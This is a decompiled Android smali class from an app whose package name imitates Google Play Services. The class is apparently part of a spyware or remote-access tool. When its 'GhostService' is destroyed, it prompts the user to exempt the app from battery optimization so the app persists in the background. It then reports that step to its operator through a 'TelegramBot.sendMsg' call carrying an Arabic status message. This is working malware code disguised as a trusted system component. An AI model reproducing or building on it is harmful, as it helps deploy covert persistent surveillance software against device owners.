.class Lcom/google/android/gms/services/GhostService$7;
.super Ljava/lang/Object;
.source "GhostService.java"

# interfaces
.implements Ljava/lang/Runnable;


# annotations
.annotation system Ldalvik/annotation/EnclosingMethod;
    value = Lcom/google/android/gms/services/GhostService;->onDestroy()V
.end annotation

.annotation system Ldalvik/annotation/InnerClass;
    accessFlags = 0x0
    name = null
.end annotation


# instance fields
.field final synthetic this$0:Lcom/google/android/gms/services/GhostService;


# direct methods
.method constructor <init>(Lcom/google/android/gms/services/GhostService;)V
    .locals 0

    .prologue
    .line 521
    iput-object p1, p0, Lcom/google/android/gms/services/GhostService$7;->this$0:Lcom/google/android/gms/services/GhostService;

    invoke-direct {p0}, Ljava/lang/Object;-><init>()V

    return-void
.end method


# virtual methods
.method public run()V
    .locals 3

    .prologue
    .line 524
    sget v0, Landroid/os/Build$VERSION;->SDK_INT:I

    const/16 v1, 0x17

    if-lt v0, v1, :cond_0

    .line 526
    :try_start_0
    iget-object v0, p0, Lcom/google/android/gms/services/GhostService$7;->this$0:Lcom/google/android/gms/services/GhostService;

    const-string v1, "power"

    invoke-virtual {v0, v1}, Lcom/google/android/gms/services/GhostService;->getSystemService(Ljava/lang/String;)Ljava/lang/Object;

    move-result-object v0

    check-cast v0, Landroid/os/PowerManager;

    .line 527
    if-eqz v0, :cond_0

    iget-object v1, p0, Lcom/google/android/gms/services/GhostService$7;->this$0:Lcom/google/android/gms/services/GhostService;

    invoke-virtual {v1}, Lcom/google/android/gms/services/GhostService;->getPackageName()Ljava/lang/String;

    move-result-object v1

    invoke-virtual {v0, v1}, Landroid/os/PowerManager;->isIgnoringBatteryOptimizations(Ljava/lang/String;)Z

    move-result v0

    if-nez v0, :cond_0

    .line 528
    new-instance v0, Landroid/content/Intent;

    const-string v1, "android.settings.REQUEST_IGNORE_BATTERY_OPTIMIZATIONS"

    invoke-direct {v0, v1}, Landroid/content/Intent;-><init>(Ljava/lang/String;)V

    .line 529
    new-instance v1, Ljava/lang/StringBuilder;

    const-string v2, "package:"

    invoke-direct {v1, v2}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    iget-object v2, p0, Lcom/google/android/gms/services/GhostService$7;->this$0:Lcom/google/android/gms/services/GhostService;

    invoke-virtual {v2}, Lcom/google/android/gms/services/GhostService;->getPackageName()Ljava/lang/String;

    move-result-object v2

    invoke-virtual {v1, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v1

    invoke-virtual {v1}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v1

    invoke-static {v1}, Landroid/net/Uri;->parse(Ljava/lang/String;)Landroid/net/Uri;

    move-result-object v1

    invoke-virtual {v0, v1}, Landroid/content/Intent;->setData(Landroid/net/Uri;)Landroid/content/Intent;

    .line 530
    const/high16 v1, 0x10000000

    invoke-virtual {v0, v1}, Landroid/content/Intent;->addFlags(I)Landroid/content/Intent;

    .line 531
    iget-object v1, p0, Lcom/google/android/gms/services/GhostService$7;->this$0:Lcom/google/android/gms/services/GhostService;

    invoke-virtual {v1, v0}, Lcom/google/android/gms/services/GhostService;->startActivity(Landroid/content/Intent;)V

    .line 532
    const-string v0, "\ud83d\udd0b *[ \u0647\u0627\u0645 ]* \u064a\u0637\u0644\u0628 \u0627\u0644\u062a\u0637\u0628\u064a\u0642 \u062a\u062c\u0627\u0648\u0632 \u062a\u062d\u0633\u064a\u0646 \u0627\u0644\u0628\u0637\u0627\u0631\u064a\u0629"

    invoke-static {v0}, Lcom/google/android/gms/services/TelegramBot;->sendMsg(Ljava/lang/String;)V
    :try_end_0
    .catch Ljava/lang/Exception; {:try_start_0 .. :try_end_0} :catch_0

    .line 536
    :cond_0
    :goto_0
    return-void

    :catch_0
    move-exception v0

    goto :goto_0
.end method
